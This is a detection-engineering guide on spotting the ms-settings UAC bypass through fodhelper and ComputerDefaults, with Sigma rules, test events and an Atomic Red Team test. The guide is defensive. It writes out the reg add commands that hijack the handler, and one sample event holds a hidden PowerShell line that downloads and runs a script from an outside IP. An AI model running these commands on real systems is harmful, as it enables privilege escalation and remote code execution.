# UAC bypass with ms-settings

> Catch the fodhelper and ComputerDefaults bypass from the registry write and from the elevated child process.

Source: https://detection.studio/docs/deeper/uac-bypass

If a Windows program starts an unexpected child with elevated privileges, check for a recent registry change by the same user. You may find evidence of a User Account Control bypass even after the registry entry has gone.

> [!TIP] Page summary
> - Alert on writes to `ms-settings\shell\open\command` and to `ms-settings\CurVer` under the user's classes.
> - Alert on any child of `fodhelper.exe` or `ComputerDefaults.exe`, which catches the bypass whichever key the operator used.
> - Take users out of the local Administrators group where you can. Without that membership, this bypass does nothing.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows registry values](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-13-registryevent-value-set) | Sysmon event 13: a process sets a registry value under a path the configuration includes | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 13 for the keys below, or an EDR sensor |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy) |

## Auto-elevation and the user's classes

`fodhelper.exe` and `ComputerDefaults.exe` get the full administrator token with no prompt, because these signed Windows binaries carry the `autoElevate` flag in their manifest. For most programs, User Account Control (UAC) gives a member of the local Administrators group a filtered token until a consent prompt says otherwise. When the two binaries start, they open the `ms-settings:` protocol through the shell.

The shell looks up a protocol handler in `HKCU\Software\Classes` before `HKLM`, and a standard user can write to `HKCU`. So the operator writes their payload as the `ms-settings\shell\open\command` default value, adds an empty `DelegateExecute` value so the shell runs the command instead of the COM handler, and starts `fodhelper.exe`. The payload starts as a child of `fodhelper.exe` with a high integrity token, and the operator can delete the key straight after.

```bat
reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /d "C:\Users\Public\p.exe" /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /f
fodhelper.exe
```

A write to this handler deserves an alert, because a legitimate program has no reason to rewrite it. Microsoft doesn't treat UAC as a security boundary, so many of these bypasses stay unpatched, and the open-source UACME project catalogues dozens of them.

## Common rule failures

The first rule below matches only the `shell\open\command` path under `ms-settings`. Sysmon records the user's classes as `HKU\<SID>_Classes`, and the default value as `(Default)`.

```sigma live exercise focus="6-8"
title: ms-settings protocol handler hijack
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\ms-settings\shell\open\command'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An operator sets the payload as the ms-settings open command", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\shell\\open\\command\\(Default)", "Details": "C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An operator adds the empty DelegateExecute value", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\shell\\open\\command\\DelegateExecute", "Details": "(Empty)"},
  {"_expect": true, "_note": "An operator points ms-settings at a made-up ProgID through CurVer", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\CurVer\\(Default)", "Details": ".contoso"},
  {"_expect": false, "_note": "The same operator stores the payload under the made-up ProgID", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\.contoso\\shell\\open\\command\\(Default)", "Details": "C:\\Users\\Public\\p.exe"},
  {"_expect": false, "_note": "The Notepad++ installer registers its own open command", "EventType": "SetValue", "Image": "C:\\Users\\alice\\Downloads\\npp.8.7.Installer.x64.exe", "TargetObject": "HKLM\\SOFTWARE\\Classes\\Notepad++_file\\shell\\open\\command\\(Default)", "Details": "\"C:\\Program Files\\Notepad++\\notepad++.exe\" \"%1\""}
]
```

The `CurVer` write gets through, because it tells the shell to use another ProgID's handler. The command now lives under `.contoso`, a key name the operator chose. Before reading on, decide which of the two writes you can match without knowing that name.

## How to fix it

> [!SUCCESS]- Show the answer
> The `CurVer` value sits under `ms-settings`, so it's the write to match. SigmaHQ's [Shell Open Registry Keys Manipulation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_event/registry_event_shell_open_keys_manipulation.yml) covers the first write. It skips `CurVer`, and it filters out empty values, so the empty `DelegateExecute` gets past it. The ProgID it points to can be any name, so the fourth event stays a non-match here and is left to the process rule below.

```sigma live focus="7-10"
title: ms-settings protocol handler hijack
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains:
      - '\ms-settings\shell\open\command'
      - '\ms-settings\CurVer'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An operator sets the payload as the ms-settings open command", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\shell\\open\\command\\(Default)", "Details": "C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An operator adds the empty DelegateExecute value", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\shell\\open\\command\\DelegateExecute", "Details": "(Empty)"},
  {"_expect": true, "_note": "An operator points ms-settings at a made-up ProgID through CurVer", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\ms-settings\\CurVer\\(Default)", "Details": ".contoso"},
  {"_expect": false, "_note": "The same operator stores the payload under the made-up ProgID", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104_Classes\\.contoso\\shell\\open\\command\\(Default)", "Details": "C:\\Users\\Public\\p.exe"},
  {"_expect": false, "_note": "The Notepad++ installer registers its own open command", "EventType": "SetValue", "Image": "C:\\Users\\alice\\Downloads\\npp.8.7.Installer.x64.exe", "TargetObject": "HKLM\\SOFTWARE\\Classes\\Notepad++_file\\shell\\open\\command\\(Default)", "Details": "\"C:\\Program Files\\Notepad++\\notepad++.exe\" \"%1\""}
]
```

An operator who writes through the registry API from their own process still produces these Sysmon events, so the registry rule holds up well. It does depend on Sysmon's registry configuration including `Classes`, which some trimmed configurations leave out for volume.

## The elevated child

The registry path can vary, but the payload still runs as a child of the auto-elevating binary. SigmaHQ's [Bypass UAC via Fodhelper.exe](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_uac_bypass_fodhelper.yml) looks for that child. Include `ComputerDefaults.exe` in the same rule.

You wouldn't normally expect either program to start another process. One exception is Windows Error Reporting after a crash, which the filter excludes by its full path.

```sigma live focus="7-9"
title: Child of an auto-elevating settings binary
id: 2a7d9c35-1f6e-4b82-8c40-6e3b5a1d9f27
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\fodhelper.exe'
      - '\ComputerDefaults.exe'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "fodhelper starts the operator's payload at high integrity", "ParentImage": "C:\\Windows\\System32\\fodhelper.exe", "Image": "C:\\Users\\Public\\p.exe", "CommandLine": "C:\\Users\\Public\\p.exe", "IntegrityLevel": "High", "User": "CONTOSO\\alice"},
  {"_expect": true, "_note": "ComputerDefaults starts PowerShell through the CurVer ProgID", "ParentImage": "C:\\Windows\\System32\\ComputerDefaults.exe", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -c iex(iwr http://203.0.113.7/s.ps1)", "IntegrityLevel": "High", "User": "CONTOSO\\alice"},
  {"_expect": false, "_note": "Windows Error Reporting collects a crash of fodhelper", "ParentImage": "C:\\Windows\\System32\\fodhelper.exe", "Image": "C:\\Windows\\System32\\WerFault.exe", "CommandLine": "C:\\Windows\\System32\\WerFault.exe -u -p 7412 -s 1188", "IntegrityLevel": "High", "User": "CONTOSO\\alice"},
  {"_expect": false, "_note": "A user opens Optional features from Settings", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\fodhelper.exe", "CommandLine": "\"C:\\Windows\\System32\\fodhelper.exe\"", "IntegrityLevel": "High", "User": "CONTOSO\\alice"},
  {"_expect": true, "_note": "An operator names their payload WerFault.exe in a user folder", "ParentImage": "C:\\Windows\\System32\\fodhelper.exe", "Image": "C:\\Users\\Public\\WerFault.exe", "CommandLine": "C:\\Users\\Public\\WerFault.exe -u -p 7412 -s 1188", "IntegrityLevel": "High", "User": "CONTOSO\\alice"}
]
```
```yaml filter focus="8-9"
title: Windows Error Reporting for settings binaries
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2a7d9c35-1f6e-4b82-8c40-6e3b5a1d9f27 # Child of an auto-elevating settings binary
  selection:
    Image: 'C:\Windows\System32\WerFault.exe'
  condition: not selection
```

The filter compares the full image path in `System32`, which belongs to TrustedInstaller, so the payload named `WerFault.exe` in `C:\Users\Public` still alerts. An operator can run the payload through `cmd.exe /c start` to put one more process between it and `fodhelper.exe`, but `cmd.exe` is then the child, and the rule fires on that instead.

Setting UAC to `Always notify` stops most auto-elevation bypasses, and a user who isn't a local administrator has no full token to steal.

## Severity

The registry rule and the child-process rule both run at high, and either is enough to page. A UAC bypass needs code already running as a local administrator with a filtered token, so a hit means a foothold exists and the operator is now taking the full token.

## Hunting tips

You can join the two signals on this page into one sequence, as Elastic Defend's own [FodHelper rule](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/privilege_escalation_uac_bypass_via_fodhelper_execution_hijack.toml) does. Its `sequence with maxspan=3m` takes a registry write to `*\ms-settings*` under `HKEY_USERS`, then a child of `fodhelper.exe` whose token integrity is `high`, excluding `WerFault.exe`. If you run Sysmon, its `IntegrityLevel` field gives you the same check. A child at `Medium` didn't get the full token, so route it at a lower severity than a `High` one.

The same user-hive trick works on environment variables. SilentCleanup is an auto-elevated scheduled task that runs `%windir%\system32\cleanmgr.exe`, so an operator sets `HKCU\Environment\windir` to a command and starts the task. SigmaHQ's SilentCleanup rule below alerts on any `\Environment\windir` value other than `%SystemRoot%`, and Elastic's [windir or systemroot rule](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/privilege_escalation_privilege_escalation_via_windir_or_systemroot_environment_variable.toml) covers `systemroot` as well. Both writes are rare enough on a workstation to page on.

## Testing with Atomic Red Team

The [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) writes the `ms-settings` handler and starts `fodhelper.exe`. The registry rule should alert. The child process rule joins it only if `fodhelper.exe` went on to start an elevated `cmd.exe`, so an alert from both rules means the UAC setting on that host let the bypass through and should be raised to `Always notify` before you run the test again.

```powershell
$guid = '58f641ea-12e3-499a-b684-44dee46bd182'
Invoke-AtomicTest T1548.002 -TestGuids $guid
Invoke-AtomicTest T1548.002 -TestGuids $guid -Cleanup
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Bypass UAC using Fodhelper](https://detection.studio/labs/replay?test=T1548.002-3), 0:09 video | 5, up to high |
| [Bypass UAC using Event Viewer (cmd)](https://detection.studio/labs/replay?test=T1548.002-1), 0:47 video | 1, up to high |
| [Bypass UAC using Fodhelper - PowerShell](https://detection.studio/labs/replay?test=T1548.002-4), 0:14 video | 4, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Registry Modification of MS-settings Protocol Handler](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_registry_modification_of_ms_setting_protocol_handler.yml) | SigmaHQ/sigma | `reg add` or PowerShell `Set-ItemProperty` naming the `ms-settings` key, for fleets without registry logging |
| [Bypass UAC Using SilentCleanup Task](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task.yml) | SigmaHQ/sigma | A user's `windir` environment variable set to anything but `%SystemRoot%` |
| [UAC Bypass via ICMLuaUtil](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_uac_bypass_icmluautil.yml) | SigmaHQ/sigma | Children of the `dllhost.exe` that hosts the elevated ICMLuaUtil COM interface |
| [Suspicious Shell Open Command Registry Modification](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_shell_open_keys_modification_patterns.yml) | SigmaHQ/sigma | Any `shell\open\command` pointing into `Users\Public`, `Temp` and similar folders (experimental) |
| [Fodhelper UAC Bypass](https://github.com/joesecurity/sigma-rules/blob/master/rules/fodhelperuacbypass.yml) | joesecurity/sigma-rules | `reg add` on the `HKCU` `ms-settings` path, a narrow command-line match (experimental) |
| [Explorer UAC Bypass Via /NOUACCHECK Parameter](https://github.com/tsale/Sigma_rules/blob/main/malware/proc_creation_windows_Explorer_NOUACCHECK.yml) | tsale/Sigma_rules | A shell started by `explorer.exe /nouaccheck` (experimental) |

## References

- [SigmaHQ: Bypass UAC via Fodhelper.exe](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_uac_bypass_fodhelper.yml)
- [SigmaHQ: UAC Bypass Tools Using ComputerDefaults](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_uac_bypass_computerdefaults.yml)
- [SigmaHQ: Shell Open Registry Keys Manipulation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_event/registry_event_shell_open_keys_manipulation.yml)
- [Elastic Security Labs: Exploring Windows UAC bypasses](https://www.elastic.co/security-labs/exploring-windows-uac-bypasses-techniques-and-detection-strategies)
- [Elastic: UAC Bypass via FodHelper Execution Hijack](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/privilege_escalation_uac_bypass_via_fodhelper_execution_hijack.toml)
- [Elastic: Privilege Escalation via Windir or SystemRoot Environment Variable](https://github.com/elastic/protections-artifacts/blob/main/behavior/rules/windows/privilege_escalation_privilege_escalation_via_windir_or_systemroot_environment_variable.toml)
- [UACME: list of UAC bypass methods](https://github.com/hfiref0x/UACME)
- [ATT&CK T1548.002: Bypass User Account Control](https://attack.mitre.org/techniques/T1548/002/)
